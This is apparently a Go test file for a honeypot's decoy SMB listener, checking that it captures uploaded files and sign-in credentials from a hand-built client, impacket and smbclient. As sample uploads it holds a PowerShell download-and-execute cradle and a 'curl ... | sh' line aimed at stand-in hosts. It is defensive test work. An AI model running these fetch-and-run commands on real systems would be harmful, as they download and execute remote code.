package listener

import (
	"bytes"
	"encoding/binary"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"sync"
	"testing"
	"time"

	"github.com/deceptionfield/deceptionfield/agent/internal/wire"
)

type uploaded struct {
	mu    sync.Mutex
	event string
	files []Upload
	got   chan struct{}
}

func uploadEngine(t *testing.T, level string, sink bool) (string, *recorder, *uploaded) {
	t.Helper()
	up := &uploaded{got: make(chan struct{}, 1)}
	m := &wire.Manifest{SchemaVersion: 1, Assets: map[string]string{},
		Listeners: []wire.Listener{{ID: "decoy", Protocol: "smb", Port: intPtr(0)}}}
	e, rec := start(t, m, 1, func(e *Engine) {
		e.SetDetail(true)
		e.SetCapture(2, level)
		if sink {
			e.SetUploads(func(event string, files []Upload) {
				up.mu.Lock()
				up.event, up.files = event, files
				up.mu.Unlock()
				up.got <- struct{}{}
			})
		}
	})
	return e.addr("decoy"), rec, up
}

// smbClient is just enough of an SMB2 client for the tests.
type smbClient struct {
	t       *testing.T
	c       net.Conn
	session uint64
	tree    uint32
	id      uint64
}

func (s *smbClient) call(command uint16, body []byte) []byte {
	s.t.Helper()
	h := make([]byte, 64)
	copy(h, smb2Magic)
	binary.LittleEndian.PutUint16(h[4:], 64)
	binary.LittleEndian.PutUint16(h[12:], command)
	binary.LittleEndian.PutUint16(h[14:], 1)
	s.id++
	binary.LittleEndian.PutUint64(h[24:], s.id)
	binary.LittleEndian.PutUint32(h[36:], s.tree)
	binary.LittleEndian.PutUint64(h[40:], s.session)
	msg := append(h, body...)
	n := len(msg)
	s.c.Write(append([]byte{0, byte(n >> 16), byte(n >> 8), byte(n)}, msg...))
	return readSMB(s.t, s.c)
}

func status(msg []byte) uint32 { return binary.LittleEndian.Uint32(msg[8:]) }

func (s *smbClient) signIn() []byte {
	negotiate := make([]byte, 36)
	binary.LittleEndian.PutUint16(negotiate[0:], 36)
	binary.LittleEndian.PutUint16(negotiate[2:], 3)
	for _, d := range []uint16{0x0202, 0x0210, 0x0302} {
		negotiate = binary.LittleEndian.AppendUint16(negotiate, d)
	}
	neg := s.call(smb2Negotiate, negotiate)
	setup := func(blob []byte) []byte {
		b := make([]byte, 24)
		binary.LittleEndian.PutUint16(b[0:], 25)
		binary.LittleEndian.PutUint16(b[12:], 64+24)
		binary.LittleEndian.PutUint16(b[14:], uint16(len(blob)))
		return append(b, blob...)
	}
	first := s.call(smb2SessionSetup, setup(ntlmNegotiate()))
	s.session = binary.LittleEndian.Uint64(first[40:])
	last := s.call(smb2SessionSetup, setup(ntlmAuthenticate("svc-backup", "CORP", "KALI", bytes.Repeat([]byte{1}, 60))))
	return append(neg[64+4:64+6], last...)
}

func utf16Body(fixed []byte, at int, text string) []byte {
	name := utf16le(text)
	binary.LittleEndian.PutUint16(fixed[at:], uint16(64+len(fixed)))
	binary.LittleEndian.PutUint16(fixed[at+2:], uint16(len(name)))
	return append(fixed, name...)
}

func (s *smbClient) treeConnect(share string) uint32 {
	body := make([]byte, 8)
	binary.LittleEndian.PutUint16(body, 9)
	r := s.call(smb2TreeConnect, utf16Body(body, 4, `\\10.20.0.5\`+share))
	if status(r) != 0 {
		s.t.Fatalf("tree connect %s: %x", share, status(r))
	}
	s.tree = binary.LittleEndian.Uint32(r[36:])
	return s.tree
}

func (s *smbClient) create(name string) ([16]byte, uint32) {
	body := make([]byte, 56)
	binary.LittleEndian.PutUint16(body, 57)
	binary.LittleEndian.PutUint32(body[24:], 0x0012019f)
	binary.LittleEndian.PutUint32(body[36:], 5) // FILE_OVERWRITE_IF
	r := s.call(smb2Create, utf16Body(body, 44, name))
	var id [16]byte
	if status(r) == 0 {
		copy(id[:], r[64+64:64+80])
	}
	return id, status(r)
}

func (s *smbClient) write(id [16]byte, offset uint64, data []byte) uint32 {
	body := make([]byte, 48)
	binary.LittleEndian.PutUint16(body, 49)
	binary.LittleEndian.PutUint16(body[2:], 64+48)
	binary.LittleEndian.PutUint32(body[4:], uint32(len(data)))
	binary.LittleEndian.PutUint64(body[8:], offset)
	copy(body[16:], id[:])
	return status(s.call(smb2Write, append(body, data...)))
}

func (s *smbClient) close(id [16]byte) uint32 {
	body := make([]byte, 24)
	binary.LittleEndian.PutUint16(body, 24)
	copy(body[8:], id[:])
	return status(s.call(smb2Close, body))
}

func TestResearchSMBTakesAFileAsAPayload(t *testing.T) {
	addr, rec, up := uploadEngine(t, "research", true)
	s := &smbClient{t: t, c: dial(t, addr)}
	signed := s.signIn()
	if dialect := binary.LittleEndian.Uint16(signed[:2]); dialect != 0x0210 {
		t.Fatalf("dialect %04x; SMB 2.1 at most while uploads are on", dialect)
	}
	setup := signed[2:]
	if status(setup) != 0 || binary.LittleEndian.Uint16(setup[64+2:]) != sessionIsGuest {
		t.Fatalf("session setup %x flags %x", status(setup), setup[64+2:64+4])
	}
	s.treeConnect("IPC$")
	if _, st := s.create("srvsvc"); st != statusAccessDenied {
		t.Fatalf("pipe open %x", st)
	}
	s.treeConnect("backups")
	id, st := s.create(`drop\invoice.exe`)
	if st != 0 {
		t.Fatalf("create %x", st)
	}
	payload := append([]byte("MZ\x90\x00"), bytes.Repeat([]byte{0x41}, 100_000)...)
	for at := 0; at < len(payload); at += smbWriteMax {
		if st := s.write(id, uint64(at), payload[at:min(len(payload), at+smbWriteMax)]); st != 0 {
			t.Fatalf("write at %d: %x", at, st)
		}
	}
	if st := s.close(id); st != 0 {
		t.Fatalf("close %x", st)
	}
	s.c.Close()
	ev := rec.next(t)
	select {
	case <-up.got:
	case <-time.After(3 * time.Second):
		t.Fatal("no upload")
	}
	up.mu.Lock()
	defer up.mu.Unlock()
	if up.event != ev.ID || len(up.files) != 1 || up.files[0].Name != `drop\invoice.exe` || up.files[0].Share != "backups" ||
		!bytes.Equal(up.files[0].Data, payload) {
		t.Fatalf("upload %q %d files", up.event, len(up.files))
	}
	if f := ev.Detail.Stream.Facts; f["uploads"] != `backups\drop\invoice.exe` || f["shares"] != "IPC$,backups" {
		t.Fatalf("facts %v", f)
	}
	if ev.Detail.Credential == nil || ev.Detail.Credential.Username != "svc-backup" {
		t.Fatalf("credential %+v", ev.Detail.Credential)
	}
	if held.Load() != 0 {
		t.Fatalf("%d bytes still counted as held", held.Load())
	}
}

func TestSMBRefusesTheSignInWithoutResearchOrAManagerThatTakesFiles(t *testing.T) {
	for _, tc := range []struct {
		level string
		sink  bool
	}{{"standard", true}, {"research", false}} {
		addr, _, _ := uploadEngine(t, tc.level, tc.sink)
		s := &smbClient{t: t, c: dial(t, addr)}
		signed := s.signIn()
		if binary.LittleEndian.Uint16(signed[:2]) != 0x0302 || status(signed[2:]) != statusLogonFailure {
			t.Fatalf("%+v: dialect %x status %x", tc, signed[:2], status(signed[2:]))
		}
		s.c.Close()
	}
}

func TestAFileOverTheLimitIsAFullDisk(t *testing.T) {
	addr, _, _ := uploadEngine(t, "research", true)
	s := &smbClient{t: t, c: dial(t, addr)}
	s.signIn()
	s.treeConnect("backups")
	id, _ := s.create("big.bin")
	if st := s.write(id, UploadMax-10, make([]byte, 20)); st != statusDiskFull {
		t.Fatalf("status %x", st)
	}
	if st := s.write(id, 0, []byte("ok")); st != 0 {
		t.Fatalf("status %x", st)
	}
	s.c.Close()
}

// With DF_IMPACKET_PYTHON naming a Python that has impacket, a real attack
// tool signs in, lists the share and puts a file (the CI suite skips this).
func TestImpacketPutsAFile(t *testing.T) {
	python := os.Getenv("DF_IMPACKET_PYTHON")
	if python == "" {
		t.Skip("DF_IMPACKET_PYTHON is not set")
	}
	addr, rec, up := uploadEngine(t, "research", true)
	host, port, _ := net.SplitHostPort(addr)
	script := `
import io, sys
from impacket.smbconnection import SMBConnection
c = SMBConnection(sys.argv[1], sys.argv[1], sess_port=int(sys.argv[2]))
c.login("svc-backup", "Winter2026!", "CORP")
print("guest", c.isGuestSession())
c.putFile("backups", "tools\\stage.ps1", io.BytesIO(b"IEX (New-Object Net.WebClient).DownloadString('http://x/a')").read)
c.logoff()
`
	out, err := exec.Command(python, "-c", script, host, port).CombinedOutput()
	if err != nil {
		t.Fatalf("impacket: %v\n%s", err, out)
	}
	ev := rec.next(t)
	select {
	case <-up.got:
	case <-time.After(5 * time.Second):
		t.Fatalf("no upload; impacket said:\n%s", out)
	}
	up.mu.Lock()
	defer up.mu.Unlock()
	if len(up.files) != 1 || up.files[0].Name != `tools\stage.ps1` || !bytes.HasPrefix(up.files[0].Data, []byte("IEX")) {
		t.Fatalf("files %+v\n%s", up.files, out)
	}
	if ev.Detail.Credential == nil || ev.Detail.Credential.Username != "svc-backup" {
		t.Fatalf("credential %+v", ev.Detail.Credential)
	}
	t.Logf("impacket: %s", out)
}

// Samba's own client writes a file the way a script on a Linux box does
// (VER-008). Skipped where smbclient is not installed.
func TestSambaSmbclientPutsAFile(t *testing.T) {
	if _, err := exec.LookPath("smbclient"); err != nil {
		t.Skip("smbclient is not installed")
	}
	addr, rec, up := uploadEngine(t, "research", true)
	host, port, _ := net.SplitHostPort(addr)
	local := filepath.Join(t.TempDir(), "stage.sh")
	body := []byte("#!/bin/sh\ncurl -s http://203.0.113.7/x | sh\n")
	if err := os.WriteFile(local, body, 0o600); err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command("smbclient", "//"+host+"/backups", "-p", port, "-U", `CORP\svc-backup%Winter2026!`,
		"-m", "SMB2", "-t", "10", "-c", `mkdir tools; put `+local+` tools\stage.sh`)
	cmd.Env = append(os.Environ(), "HOME="+t.TempDir())
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("smbclient: %v\n%s", err, out)
	}
	ev := rec.next(t)
	select {
	case <-up.got:
	case <-time.After(5 * time.Second):
		t.Fatalf("no upload; smbclient said:\n%s", out)
	}
	up.mu.Lock()
	defer up.mu.Unlock()
	if len(up.files) != 1 || up.files[0].Name != `tools\stage.sh` || !bytes.Equal(up.files[0].Data, body) {
		t.Fatalf("files %+v\n%s", up.files, out)
	}
	if ev.Detail.Credential == nil || ev.Detail.Credential.Username != "svc-backup" {
		t.Fatalf("credential %+v", ev.Detail.Credential)
	}
	t.Logf("smbclient: %s", out)
}
